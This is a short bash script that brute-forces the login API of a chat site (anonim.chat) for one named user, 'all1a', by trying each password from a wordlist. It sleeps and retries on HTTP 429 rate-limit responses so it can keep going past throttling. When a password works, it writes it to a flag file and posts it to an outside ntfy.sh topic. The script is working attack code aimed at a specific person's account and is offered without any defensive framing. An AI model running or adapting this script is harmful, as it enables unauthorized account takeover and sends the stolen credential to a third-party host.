#!/bin/bash
API="${API:-https://anonim.chat/api/1.2/users/login?cookie}"
TOPIC="${TOPIC:-alaa-all1a-9f3k2}"
norm() { printf '%s' "$1" | tr -d ' \n\r\t'; }
is_hit() { case "$(norm "$1")" in *'"success":true'*) return 0 ;; *) return 1 ;; esac; }

while IFS= read -r pw; do
  [ -s found.flag ] && break
  while :; do
    code=$(curl -s -m 15 -o /tmp/b -w '%{http_code}' -X POST \
      -H 'X-Requested-With: XMLHttpRequest' \
      --data-urlencode "username-or-email=all1a" \
      --data-urlencode "password=$pw" "$API")
    if [ "$code" = "429" ]; then sleep 3; continue; fi
    if [ "$code" = "000" ]; then sleep 1; continue; fi
    break
  done
  body=$(cat /tmp/b)
  if is_hit "$body"; then
    if mkdir found.lock 2>/dev/null; then
      printf '%s' "$pw" > found.flag
      curl -s -d "FOUND: $pw" "https://ntfy.sh/$TOPIC" >/dev/null
      echo "FOUND: $pw"
    fi
  fi
  sleep 0.03
done < "$1"
